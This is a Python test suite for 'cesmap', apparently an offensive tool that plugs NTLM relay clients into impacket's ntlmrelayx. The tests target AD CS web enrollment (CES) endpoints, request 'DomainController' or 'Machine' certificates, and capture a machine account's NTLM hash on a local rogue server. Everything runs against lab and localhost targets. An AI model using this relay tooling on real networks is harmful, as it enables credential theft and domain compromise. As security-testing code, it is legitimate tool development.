"""Relay plugin against the installed impacket, plus a live handshake with the rogue server."""

from __future__ import annotations

import base64
import http.client
import re
import threading
from types import SimpleNamespace

from cryptography import x509
from impacket.examples.ntlmrelayx.attacks import ProtocolAttack, PROTOCOL_ATTACKS
from impacket.examples.ntlmrelayx.clients import ProtocolClient, PROTOCOL_CLIENTS
from impacket.examples.ntlmrelayx.clients.httprelayclient import HTTPRelayClient
from impacket.nt_errors import STATUS_ACCESS_DENIED, STATUS_SUCCESS

from cesmap import csr, wstep
from cesmap.relay import cesattack, cesrelay, cesrelayclient
from cesmap.relay.cesattack import CESAttack
from cesmap.relay.cesrelayclient import CESHTTPSRelayClient, CESRelayClient
from cesmap.rogue import RogueServer

from conftest import build_type3


def test_plugin_classes_match_impacket_interfaces():
    assert issubclass(CESRelayClient, ProtocolClient)
    assert issubclass(CESHTTPSRelayClient, HTTPRelayClient)
    assert issubclass(CESAttack, ProtocolAttack)
    assert set(CESAttack.PLUGIN_NAMES) == {"HTTP", "HTTPS"}
    assert cesrelayclient.PROTOCOL_CLIENT_CLASSES == ["CESRelayClient", "CESHTTPSRelayClient"]
    for name in ("initConnection", "sendNegotiate", "sendAuth", "keepAlive", "killConnection"):
        assert callable(getattr(CESHTTPSRelayClient, name))


def test_register_plugins_maps_both_schemes():
    original = {
        "clients": {key: PROTOCOL_CLIENTS.get(key) for key in ("HTTP", "HTTPS")},
        "attacks": {key: PROTOCOL_ATTACKS.get(key) for key in ("HTTP", "HTTPS")},
    }
    try:
        cesrelay.register_plugins()
        assert PROTOCOL_CLIENTS["HTTP"] is CESRelayClient
        assert PROTOCOL_CLIENTS["HTTPS"] is CESHTTPSRelayClient
        assert PROTOCOL_ATTACKS["HTTP"] is CESAttack
        assert PROTOCOL_ATTACKS["HTTPS"] is CESAttack
    finally:
        for key, value in original["clients"].items():
            if value is not None:
                PROTOCOL_CLIENTS[key] = value
        for key, value in original["attacks"].items():
            if value is not None:
                PROTOCOL_ATTACKS[key] = value


def _target(url: str) -> SimpleNamespace:
    import urllib.parse

    parsed = urllib.parse.urlsplit(url)
    return SimpleNamespace(
        scheme=parsed.scheme,
        netloc=parsed.netloc,
        hostname=parsed.hostname,
        port=parsed.port,
        path=parsed.path,
        query=parsed.query,
    )


def _config(template: str) -> SimpleNamespace:
    return SimpleNamespace(template=template, isADCSAttack=True, lootdir="loot")


def test_prepare_builds_wstep_with_template():
    client = CESHTTPSRelayClient(
        _config("DomainController"),
        _target("https://ca01.lab.local/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES"),
    )
    client._prepare()
    assert client.template == "DomainController"
    assert "RequestSecurityToken" in client.rst_body
    assert client.rst_body.count("RequestSecurityToken") >= 2
    match = re.search(r'base64binary"[^>]*>([A-Za-z0-9+/=]*)</', client.rst_body)
    der = base64.b64decode(match.group(1))
    request = x509.load_der_x509_csr(der)
    value = request.extensions.get_extension_for_oid(csr.OID_ENROLL_CERTTYPE).value.value
    assert b"DomainController" in value
    assert client.csr.private_key is not None


def test_client_defaults_to_machine_template():
    client = CESHTTPSRelayClient(_config(None), _target("https://ca01.lab.local/CA_CES_UsernamePassword/service.svc/CES"))
    assert client.template == "Machine"


def test_attack_not_ces_detection():
    attack = CESAttack(
        config=SimpleNamespace(),
        client=None,
        username="LAB/alice",
        target=SimpleNamespace(path="/certsrv/certfnsh.asp"),
    )
    assert attack._is_ces() is False
    attack.target = SimpleNamespace(path="/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES")
    assert attack._is_ces() is True


def test_relay_client_full_handshake_against_rogue(tmp_path):
    server = RogueServer("127.0.0.1", 0, output_dir=str(tmp_path), use_tls=False)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        port = server.server_address[1]
        client = CESRelayClient(
            _config("Machine"),
            _target("http://127.0.0.1:%d/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES" % port),
        )
        client.initConnection()
        type1 = b"NTLMSSP\x00" + (1).to_bytes(4, "little") + (0x00008201).to_bytes(4, "little") + b"\x00" * 16
        challenge = client.sendNegotiate(type1)
        assert challenge is not None
        assert challenge["challenge"] == server.challenge
        assert "NTLM" in client.auth_offered

        type3 = build_type3("SRV01$", "LAB", "machine-pass", server.challenge)
        _, status = client.sendAuth(type3)
        assert status == STATUS_SUCCESS
        assert client.laststatus == 500

        result = wstep.parse_rstr(client.lastresult, client.laststatus)
        assert result.state == wstep.DENIED
        assert result.error_name == "CERTSRV_E_ENROLL_DENIED"

        hashes = [item for item in server.captures if item.get("kind") == "ntlm"]
        assert hashes and hashes[0]["user"] == "SRV01$"
        assert hashes[0]["domain"] == "LAB"
        client.killConnection()
    finally:
        server.shutdown()
        server.server_close()


def test_relay_client_rejects_non_ntlm_endpoint():
    """A Kerberos-only CES answers Negotiate without NTLM: sendNegotiate must refuse."""

    class KerberosOnly:
        def __init__(self):
            self.headers = {}

        def request(self, *args, **kwargs):
            self.headers = kwargs.get("headers") or {}

        def getresponse(self):
            class Response:
                status = 401

                class headers:
                    @staticmethod
                    def get_all(name):
                        return ['Negotiate']

                @staticmethod
                def read():
                    return b""

            return Response()

        def close(self):
            pass

    client = CESHTTPSRelayClient(
        _config("Machine"), _target("https://ca01.lab.local/CA_CES_Kerberos/service.svc/CES")
    )
    client.session = KerberosOnly()
    client.path = "/CA_CES_Kerberos/service.svc/CES"
    client.query = ""
    assert client.sendNegotiate(b"") is False
    assert client.auth_offered == ["Negotiate"]
